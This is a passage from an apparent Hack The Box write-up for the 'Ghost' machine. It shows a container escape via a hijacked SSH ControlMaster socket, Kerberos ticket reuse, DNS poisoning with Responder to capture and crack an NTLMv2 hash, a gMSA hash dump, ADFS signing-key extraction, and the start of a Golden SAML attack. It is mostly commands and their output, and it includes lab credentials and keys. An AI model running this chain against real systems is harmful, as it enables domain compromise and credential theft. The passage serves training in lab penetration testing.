drwxr-xr-x   1 root root 4096 Jul  1  2024 usr
drwxr-xr-x   1 root root 4096 Jul  1  2024 var
```

## Container Escape via SSH ControlMaster

so it's a container
since ip is not recognized as a valid command we can inspect `/proc/net/route` and `/proc/net/arp`

```bash
root@36b733906694:/# cat /etc/hosts
cat /etc/hosts
127.0.0.1	localhost
::1	localhost ip6-localhost ip6-loopback
fe00::0	ip6-localnet
ff00::0	ip6-mcastprefix
ff02::1	ip6-allnodes
ff02::2	ip6-allrouters
10.0.0.254	windows-host
172.18.0.3	36b733906694
root@36b733906694:/# cat /proc/net/route
cat /proc/net/route
Iface	Destination	Gateway 	Flags	RefCnt	Use	Metric	Mask		MTU	Window	IRTT
eth0	00000000	010012AC	0003	0	0	0	00000000	0	0	0
eth0	000012AC	00000000	0001	0	0	0	0000FFFF	0	0	0
root@36b733906694:/# cat /proc/net/arp
cat /proc/net/arp
IP address       HW type     Flags       HW address            Mask     Device
172.18.0.2       0x1         0x2         02:42:ac:12:00:02     *        eth0
172.18.0.1       0x1         0x2         02:42:35:38:c9:ca     *        eth0
root@36b733906694:/#
```

so we are on `172.18.0.3/16` and also there is another container on `172.18.0.2`
but first checking out `docker-entrypoint.sh` file at the root dir we can observe

```bash
root@36b733906694:/# cat docker*
#!/bin/bash

mkdir /root/.ssh
mkdir /root/.ssh/controlmaster
printf 'Host *\n  ControlMaster auto\n  ControlPath ~/.ssh/controlmaster/%%r@%%h:%%p\n  ControlPersist yes' > /root/.ssh/config

exec /app/ghost_intranet
```

now this leads us to a controlmaster config

```bash
root@36b733906694:~/.ssh# ls -la
total 32
drwxr-xr-x 1 root root 4096 Jul  5  2024 .
drwx------ 1 root root 4096 Jul  5  2024 ..
-rw-r--r-- 1 root root   92 Jul 18 21:01 config
drwxr-xr-x 1 root root 4096 Jul 18 21:02 controlmaster
-rw------- 1 root root  978 Jul  5  2024 known_hosts
-rw-r--r-- 1 root root  142 Jul  5  2024 known_hosts.old
root@36b733906694:~/.ssh# cat config
Host *
  ControlMaster auto
  ControlPath ~/.ssh/controlmaster/%r@%h:%p
  ControlPersist yes
root@36b733906694:~/.ssh# ls -la controlmaster
ls -la controlmaster
total 12
drwxr-xr-x 1 root root 4096 Jul 18 21:02 .
drwxr-xr-x 1 root root 4096 Jul  5  2024 ..
srw------- 1 root root    0 Jul 18 21:02 florence.ramirez@ghost.htb@dev-workstation:22
```

we can now login as `florence.ramirez`
make sure we have a proper terminal
```
suspend the current rev shell and then
stty raw -echo; fg
python3 -c "import pty;pty.spawn('/bin/bash')"
export TERM=xterm
```

we observe we are in the `172.18.0.2` machine

```bash
root@36b733906694:~/.ssh# ssh florence.ramirez@ghost.htb@dev-workstation
ssh florence.ramirez@ghost.htb@dev-workstation
Last login: Thu Feb  1 23:58:45 2024 from 172.18.0.1
florence.ramirez@LINUX-DEV-WS01:/$ hostname
hostname
LINUX-DEV-WS01
florence.ramirez@LINUX-DEV-WS01:/$ hostname -I
hostname -I
172.18.0.2
florence.ramirez@LINUX-DEV-WS01:/$
```

I can see `ksu` binary with SUID permissions

```bash
florence.ramirez@LINUX-DEV-WS01:/$ find / -perm -4000 2>/dev/null
find / -perm -4000 2>/dev/null
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/mount
/usr/bin/ksu
/usr/lib/openssh/ssh-keysign
florence.ramirez@LINUX-DEV-WS01:/$ ksu
ksu
WARNING: Your password may be exposed if you enter it here and are logged
         in remotely using an unsecure (non-encrypted) channel.
Kerberos password for root@GHOST.HTB: : 123456789

ksu: Client not found in Kerberos database while getting initial credentials
Authentication failed.
```

we need password which we don't have but we can check `klist`

```bash
Ticket cache: FILE:/tmp/krb5cc_50
Default principal: florence.ramirez@GHOST.HTB

Valid starting     Expires            Service principal
07/19/26 00:29:01  07/19/26 10:29:01  krbtgt/GHOST.HTB@GHOST.HTB
	renew until 07/20/26 00:29:01
```

## Kerberos Ticket and Lateral Movement

transferring this ticket over to my host machine

```zsh
❯ echo 'BQQADAABAAgAAAAAAAAAAAAAAAEAAAABAAAACUdIT1NULkhUQgAAABBmbG9yZW5jZS5yYW1pcmV6
[snip]
v3lIAXWUpHT4sF2UVzGVcsrSGaN6+nxYgX9RePq/H/jnjDcDL1G2g6FmQ3kovw8wGq2VIEFWS8Dh
gO7oA0R0f+G7GeP8Xut7RSBgjRJnGN3HTMm0/OBDMUc3T2GZ962RB1hsw0m060YOffIAAAAA' | base64 -d > florence.krb5cc
❯ export KRB5CCNAME=florence.krb5cc
❯ klist
Ticket cache: FILE:florence.krb5cc
Default principal: florence.ramirez@GHOST.HTB

Valid starting       Expires              Service principal
07/19/2026 05:59:01  07/19/2026 15:59:01  krbtgt/GHOST.HTB@GHOST.HTB
	renew until 07/20/2026 05:59:01
```

I will also copy the `/etc/krb5.conf` from ws01

```zsh
florence.ramirez@LINUX-DEV-WS01:~$ cat /etc/krb5.conf
[logging]
    default = FILE:/var/log/krb5.log
    kdc = FILE:/var/log/kdc.log
    admin_server = FILE:/var/log/kadmind.log

[libdefaults]
    default_realm = GHOST.HTB
    dns_lookup_realm = false
    dns_lookup_kdc = false

[realms]
    GHOST.HTB = {
        kdc = dc01.ghost.htb
        admin_server = dc01.ghost.htb
        default_domain = GHOST.HTB
    }
    ghost.htb = {
        kdc = dc01.ghost.htb
        admin_server = dc01.ghost.htb
        default_domain = ghost.htb
    }
    GHOST = {
        kdc = dc01.ghost.htb
        admin_server = dc01.ghost.htb
        default_domain = GHOST.HTB
    }

[domain_realm]
    .ghost.htb = GHOST.HTB
    ghost.htb = GHOST.HTB
```

now using ticket with faketime

```zsh
❯ nxs ghost.htb -T florence.krb5cc --verbose

nxs v0.3.5 ghost.htb · florence.ramirez  · 10 protocols

  [*] clock skew: 5m 37s (DC time: 2026-07-20 03:05:21) — using faketime

  [-] SSH    NO       port filtered
  [?] WINRM  UNCLEAR  no clear auth result
  [-] MSSQL  NO       Schema mismatch detected for table 'hosts' in protocol 'MSSQL'
  [-] FTP    NO       port filtered
  [-] VNC    NO       port filtered
  [*] RDP    AUTH     auth ok
  [-] NFS    NO       port filtered
  [+] WMI    EXEC     command execution
      ↳ [*] Windows Server 2022 Build 20348 (name:DC01) (domain:ghost.htb)
  [+] LDAP   READ     Enumerated 14 domain users: GHOST.HTB
      ↳ [*] Enumerated 14 domain users: GHOST.HTB
      ↳ -Username-                    -Last PW Set-       -BadPW-  -Description-
      ↳ Administrator                 2024-07-03 00:41:35 0        Built-in account for administering the computer/domain
      ↳ Guest                         <never>             0        Built-in account for guest access to the computer/domain
      ↳ krbtgt                        2024-01-30 22:57:23 0        Key Distribution Center Service Account
      ↳ kathryn.holland               2024-02-02 04:18:11 0
      ↳ cassandra.shelton             2024-02-02 04:18:11 0
      ↳ robert.steeves                2024-02-02 04:18:11 0
      ↳ florence.ramirez              2024-02-02 04:18:11 0
      ↳ justin.bradley                2024-02-02 04:18:11 0
      ↳ arthur.boyd                   2024-02-02 04:18:11 0
      ↳ beth.clark                    2024-02-02 04:18:11 0
      ↳ charles.gray                  2024-02-02 04:18:11 0
      ↳ jason.taylor                  2024-02-02 04:18:11 0
      ↳ intranet_principal            2024-02-02 04:18:11 0
      ↳ gitea_temp_principal          2024-02-02 04:18:11 0
  [+] SMB    READ     NETLOGON[READ], SYSVOL[READ], Users[READ]
      ↳ IPC$            READ                   Remote IPC
      ↳ NETLOGON        READ                   Logon server share
      ↳ SYSVOL          READ                   Logon server share
      ↳ Users           READ
```

## GMSA and ADFS Dump

we can now use this ticket for smb, we can see we have read access on Users share
I wasn't able to use smbclient so I switched to the impacket one

```zsh
❯ export KRB5CCNAME=tickets/florence.krb5cc
❯ faketime -f "+5m" smbclient.py -k -no-pass -dc-ip 10.129.152.87 'GHOST.HTB/florence.ramirez@DC01.ghost.htb'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# shares
Share Name                Type            Comment
----------------------------------------------------------------------
ADMIN$                    DISK (SPECIAL)  Remote Admin
C$                        DISK (SPECIAL)  Default share
IPC$                      IPC (SPECIAL)   Remote IPC
NETLOGON                  DISK            Logon server share
SYSVOL                    DISK            Logon server share
Users                     DISK
#
```

## DNS Poisoning and Responder

there wasn't much info smb was giving, if we recall intranet forums there was one forum which stands out on its technical details

```
Cannot connect to BitBucket

Hello all, I tried to connect to bitbucket.ghost.htb but it doesn't work. Any idea why? I have a script that checks the pipeline results and it works in Gitea, I tried adapting it to Bitbucket and it works locally but I can't test it on our servers

Author: justin.bradley

Replies:

- kathryn.holland:
  Hello Justin, the migration is not ready yet, so the DNS entry is not configured. It shouldn't take much longer, so you can keep running the script
```

now since we have ticket, doing a bit of research I found we can add a custom domain via our ticket authentication, but later I realised we can also use bloodyAD too

```zsh
❯ export KRB5CCNAME=tickets/florence.krb5cc
❯ faketime -f "+5m" bloodyAD --host dc01.ghost.htb -d ghost.htb -u florence.ramirez -k add dnsRecord bitbucket 10.10.14.78
[+] bitbucket has been successfully added
```

now running responder so it challenges it for authentication

```zsh
❯ sudo responder -I tun0 -v
[sudo] password for nicetrykiddo:
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[+] Listening for events...

[HTTP] Sending NTLM authentication request to 10.129.152.87
[HTTP] GET request from: ::ffff:10.129.152.87  URL: /
[HTTP] NTLMv2 Client   : 10.129.152.87
[HTTP] NTLMv2 Username : ghost\justin.bradley
[HTTP] NTLMv2 Hash     : justin.bradley::ghost:1bd3071d7171704c:57686060910F6C70963B6E11333F4939:01010000000000008234F0E0B517DD0102466BFC32C8C44700000000020008005A0041005900430001001E00570049004E002D004D00440054004C0059005A0039004D005A0054004500040014005A004100590043002E004C004F00430041004C0003003400570049004E002D004D00440054004C0059005A0039004D005A00540045002E005A004100590043002E004C004F00430041004C00050014005A004100590043002E004C004F00430041004C00080030003000000000000000000000000040000095F643667A7162712E3B894B858D9C6614C1AB1800EFCD8FDF54C69144D2D8250A001000000000000000000000000000000000000900300048005400540050002F006200690074006200750063006B00650074002E00670068006F00730074002E006800740062000000000000000000
```

we have hash for justin, running hashcat on it with rockyou wordlist gives us the following password

```
JUSTIN.BRADLEY::ghost:1bd3071d7171704c:57686060910f6c70963b6e11333f4939:01010000000000008234f0e0b517dd0102466bfc32c8c44700000000020008005a0041005900430001001e00570049004e002d004d00440054004c0059005a0039004d005a0054004500040014005a004100590043002e004c004f00430041004c0003003400570049004e002d004d00440054004c0059005a0039004d005a00540045002e005a004100590043002e004c004f00430041004c00050014005a004100590043002e004c004f00430041004c00080030003000000000000000000000000040000095f643667a7162712e3b894b858d9c6614c1ab1800efcd8fdf54c69144d2d8250a001000000000000000000000000000000000000900300048005400540050002f006200690074006200750063006b00650074002e00670068006f00730074002e006800740062000000000000000000:Qwertyuiop1234$$
```

testing the password

```zsh
❯ nxs ghost.htb -u justin.bradley -p 'Qwertyuiop1234$$'

nxs v0.3.5 ghost.htb · justin.bradley:Qwertyuiop1234$$ · 10 protocols

  [+] WINRM  EXEC     ghost\justin.bradley
  [+] WMI    EXEC     command execution
  [-] MSSQL  NO       Schema mismatch detected for table 'hosts' in protocol 'MSSQL'
  [*] RDP    AUTH     auth ok
  [+] LDAP   READ     Enumerated 14 domain users: ghost.htb
  [-] NFS    NO       Schema mismatch detected for table 'hosts' in protocol 'NFS'
  [-] SSH    NO       port filtered
  [-] VNC    NO       Authentication failed
  [+] SMB    READ     NETLOGON[READ], SYSVOL[READ], Users[READ]
  [-] FTP    NO       port filtered
```


```powershell
*Evil-WinRM* PS C:\Users\justin.bradley> tree /f
Folder PATH listing
Volume serial number is 2804-C13F
C:.
+---Desktop
¦       user.txt
¦
+---Documents
¦   +---WindowsPowerShell
¦           Microsoft.PowerShell_profile.ps1
¦
+---Downloads
+---Favorites
+---Links
+---Music
+---Pictures
+---Saved Games
+---Videos
```

there is also a ps1 file in Documents

```powershell
*Evil-WinRM* PS C:\Users\justin.bradley\Documents\WindowsPowerShell> cat Mic*
Set-PSReadLineOption -HistorySaveStyle SaveNothing
```

well now time to run bloodhound
expanding outbound object control for justin we can observe, they have `ReadGMSAPassword` rights over `ADFS_GMSA$`

lets abuse it to get NT hash

```zsh
❯ gMSADumper.py -u 'justin.bradley' -p 'Qwertyuiop1234$$' -d 'GHOST.HTB'
Users or groups who can read password for adfs_gmsa$:
 > DC01$
 > justin.bradley
adfs_gmsa$:::32e35adb7636bf4d12332d16afcb651f
adfs_gmsa$:aes256-cts-hmac-sha1-96:ed3e7e53f823818aed4b7c1a765105bf821445aa190e1da643ba6427b0966226
adfs_gmsa$:aes128-cts-hmac-sha1-96:eadfad085b640fc31ef9cce180947b07
```

we have winrm access

```zsh
❯ nxs ghost.htb -u 'adfs_gmsa$' -H 32e35adb7636bf4d12332d16afcb651f

nxs v0.3.5 ghost.htb · adfs_gmsa$:32e35adb7636bf4d12332d16afcb651f · 10 protocols

  [-] SSH    NO       port filtered
  [*] RDP    AUTH     auth ok
  [-] MSSQL  NO       Schema mismatch detected for table 'hosts' in protocol 'MSSQL'
  [+] WINRM  EXEC     ghost\adfs_gmsa$
  [+] WMI    EXEC     command execution
  [-] FTP    NO       port filtered
  [-] VNC    NO       port filtered
  [-] NFS    NO       port filtered
  [+] LDAP   READ     Enumerated 14 domain users: ghost.htb
  [+] SMB    READ     NETLOGON[READ], SYSVOL[READ], Users[READ]
```

now with a ADFS winrm connection I will use `ADFSDump.exe` from sharp collection and upload it on the machine

```zsh
*Evil-WinRM* PS C:\users\adfs_gmsa$> .\ADFSDump.exe
    ___    ____  ___________ ____
   /   |  / __ \/ ____/ ___// __ \__  ______ ___  ____
  / /| | / / / / /_   \__ \/ / / / / / / __ `__ \/ __ \
 / ___ |/ /_/ / __/  ___/ / /_/ / /_/ / / / / / / /_/ /
/_/  |_/_____/_/    /____/_____/\__,_/_/ /_/ /_/ .___/
                                              /_/
Created by @doughsec


## Extracting Private Key from Active Directory Store
[-] Domain is ghost.htb
[-] Private Key: FA-DB-3A-06-DD-CD-40-57-DD-41-7D-81-07-A0-F4-B3-14-FA-2B-6B-70-BB-BB-F5-28-A7-21-29-61-CB-21-C7


[-] Private Key: 8D-AC-A4-90-70-2B-3F-D6-08-D5-BC-35-A9-84-87-56-D2-FA-3B-7B-74-13-A3-C6-2C-58-A6-F4-58-FB-9D-A1


## Reading Encrypted Signing Key from Database
[-] Encrypted Token Signing Key Begin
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
[-] Encrypted Token Signing Key End

[-] Certificate value: 0818F900456D4642F29C6C88D26A59E5A7749EBC
[-] Store location value: CurrentUser
[-] Store name value: My

## Reading The Issuer Identifier
[-] Issuer Identifier: http://federation.ghost.htb/adfs/services/trust
[-] Detected AD FS 2019
[-] Uncharted territory! This might not work...
## Reading Relying Party Trust Information from Database
[-]
core.ghost.htb
 ==================
    Enabled: True
    Sign-In Protocol: SAML 2.0
    Sign-In Endpoint: https://core.ghost.htb:8443/adfs/saml/postResponse
    Signature Algorithm: http://www.w3.org/2001/04/xmldsig-more#rsa-sha256
    SamlResponseSignatureType: 1;
    Identifier: https://core.ghost.htb:8443
    Access Policy: <PolicyMetadata xmlns:i="http://www.w3.org/2001/XMLSchema-instance" xmlns="http://schemas.datacontract.org/2012/04/ADFS">
  <RequireFreshAuthentication>false</RequireFreshAuthentication>
  <IssuanceAuthorizationRules>
    <Rule>
      <Conditions>
        <Condition i:type="AlwaysCondition">
          <Operator>IsPresent</Operator>
        </Condition>
      </Conditions>
    </Rule>
  </IssuanceAuthorizationRules>
</PolicyMetadata>


    Access Policy Parameter:

    Issuance Rules: @RuleTemplate = "LdapClaims"
@RuleName = "LdapClaims"
c:[Type == "http://schemas.microsoft.com/ws/2008/06/identity/claims/windowsaccountname", Issuer == "AD AUTHORITY"]
 => issue(store = "Active Directory", types = ("http://schemas.xmlsoap.org/ws/2005/05/identity/claims/upn", "http://schemas.xmlsoap.org/claims/CommonName"), query = ";userPrincipalName,sAMAccountName;{0}", param = c.Value);


*Evil-WinRM* PS C:\users\adfs_gmsa$>
```

# Root
## Golden SAML Attack

we have the above output with very interesting results like private key and token signing key
now we go back on port 8443 which has the federation login portal
trying to login with known credentials `justin.bradley@ghost.htb:Qwertyuiop1234$$`
we see the page with following content

```
Sorry, this page is only currently available to the Administrator

You are currently logged in as: justin.bradley
```

but there is an interesting post request

```
curl 'https://core.ghost.htb:8443/adfs/saml/postResponse' \
  -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-raw 'SAMLResponse=PHNhbWxwO...[snip]...Glvbj48L3NhbWxwOlJlc3BvbnNlPg%3D%3D'
```

in cyberchef again doing a decoding first from base64 and then xml beautify

```xml
<samlp:Response ID="_eb86136c-778f-406f-a199-7d2133c58f61" Version="2.0" IssueInstant="2026-07-19T22:11:32.103Z" Destination="https://core.ghost.htb:8443/adfs/saml/postResponse" Consent="urn:oasis:names:tc:SAML:2.0:consent:unspecified" InResponseTo="_12b651f6b9e2c996e3a6f27a565ee88592a56fca"
	xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
	<Issuer
		xmlns="urn:oasis:names:tc:SAML:2.0:assertion">http://federation.ghost.htb/adfs/services/trust
	</Issuer>
	<samlp:Status>
		<samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success" />
	</samlp:Status>
	<Assertion ID="_5657596c-9495-4ff0-b5a2-03b341c965a6" IssueInstant="2026-07-19T22:11:32.056Z" Version="2.0"
		xmlns="urn:oasis:names:tc:SAML:2.0:assertion">
		<Issuer>http://federation.ghost.htb/adfs/services/trust</Issuer>
		<ds:Signature
			xmlns:ds="http://www.w3.org/2000/09/xmldsig#">
			<ds:SignedInfo>
				<ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#" />
				<ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256" />
				<ds:Reference URI="#_5657596c-9495-4ff0-b5a2-03b341c965a6">
					<ds:Transforms>
						<ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature" />
						<ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#" />
					</ds:Transforms>
					<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256" />
					<ds:DigestValue>RgiY2GIgb6Zq1IHbJQhZbHUuKVNp76pdBtOkdeR0RbE=</ds:DigestValue>
				</ds:Reference>
			</ds:SignedInfo>
